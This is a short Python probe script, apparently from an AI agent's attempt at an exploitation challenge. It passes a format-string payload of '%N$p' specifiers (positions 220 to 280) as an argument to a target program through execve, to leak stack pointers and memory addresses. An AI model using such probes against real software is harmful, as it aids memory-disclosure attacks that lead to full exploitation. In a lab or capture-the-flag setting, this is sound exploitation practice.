#!/usr/bin/env python3
import sys

sys.path.insert(0, "/work/solve/attempt-codex-01")
from payload_runner_execve import run_execve

print("=== NONCE:EXECVE-SINGLE-PROBE-168-CODEX-01 ===", flush=True)
argv0 = b"Z"
fmt = b".".join(f"%{i}$p".encode() for i in range(220, 281))
extras = [b"ABCDEF", b"", b"GHIJKL", b""]
rc, out, err = run_execve(argv0, [fmt] + extras)
print(f"rc={rc}")
print(out.decode("latin-1", "replace"))
if err:
    print("ERR", err.decode("latin-1", "replace"))
